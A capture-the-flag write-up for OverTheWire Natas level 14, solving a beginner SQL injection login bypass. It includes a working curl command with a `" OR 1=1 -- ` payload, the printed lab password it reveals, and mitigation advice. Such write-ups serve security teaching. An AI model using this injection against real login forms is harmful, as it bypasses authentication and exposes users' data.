# OverTheWire Natas — Level 14

**Platform:** OverTheWire Natas (free web wargame — no account, no payment)
**Lab type:** Web security / SQL injection (authentication bypass)
**Difficulty:** Beginner
**Solved:** 9 December 2026
**Connection:** `http://natas14.natas.labs.overthewire.org/` (password from Level 13)

## Objective

Find the password for natas15. The page is a login form (username + password).

## Solution

1. Log in as `natas14` (password from Level 13). The login form posts `username` and `password`. The query is built by string concatenation (visible in `index-source.html`), roughly:
   ```sql
   SELECT * FROM users WHERE username="<username>" AND password="<password>"
   ```
2. Break out of the username string with a double quote and make the WHERE clause always true:
   ```
   curl -u natas14:<password> -d 'username=" OR 1=1 -- &password=x&debug=1' http://natas14.natas.labs.overthewire.org/
   ```
   The query becomes `... WHERE username="" OR 1=1 -- " AND password="x"`, the `-- ` comments out the rest, and the first row (natas15) is returned.
   Output:
   ```
   Successful login! The password for natas15 is GB6USCJYJjwLyYhZUNkE1NwDueiTow6g
   ```

## Result

Password for natas15: `GB6USCJYJjwLyYhZUNkE1NwDueiTow6g` — verified by logging in as natas15 (HTTP 200).

## Practical Explanation

- **SQL injection:** user input concatenated into a query lets the attacker rewrite the query's logic. `" OR 1=1 -- ` turns the password check into a tautology.
- **The first row wins:** the query returns the first matching user, whose password is then displayed — no valid credentials needed.

## Lessons Learned

- A login that says "Successful login!" for an injected username is the classic SQLi confirmation.
- `-- ` (with trailing space) comments out the remainder of the query; the quote type must match the query's quoting (double quote here).

## Mitigation

- Use prepared statements / parameterised queries — never concatenate user input into SQL.
- Store passwords hashed (bcrypt/argon2) and compare hashes; never return another user's password on login.
